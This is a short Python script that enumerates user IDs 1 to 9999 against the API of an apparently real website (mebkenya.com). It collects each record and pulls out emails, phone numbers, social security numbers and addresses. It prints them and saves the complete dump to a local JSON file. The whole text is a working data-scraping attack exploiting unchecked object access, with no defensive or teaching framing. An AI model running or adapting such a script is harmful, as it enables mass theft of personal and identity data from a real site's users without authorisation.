# Extract all user data
import requests
import json

base_url = "https://mebkenya.com/api/user/"
headers = {"Authorization": "Bearer TOKEN"}
users_data = []

for user_id in range(1, 10000):
    try:
        response = requests.get(
            f"{base_url}{user_id}", 
            headers=headers,
            timeout=5
        )
        
        if response.status_code == 200:
            user_data = response.json()
            users_data.append(user_data)
            
            # Extract sensitive fields
            sensitive_info = {
                "id": user_id,
                "email": user_data.get("email"),
                "phone": user_data.get("phone"),
                "ssn": user_data.get("ssn"),
                "address": user_data.get("address")
            }
            print(f"[+] User {user_id}: {sensitive_info}")
            
    except Exception as e:
        continue

# Save complete dump
with open("user_dump.json", "w") as f:
    json.dump(users_data, f, indent=2)
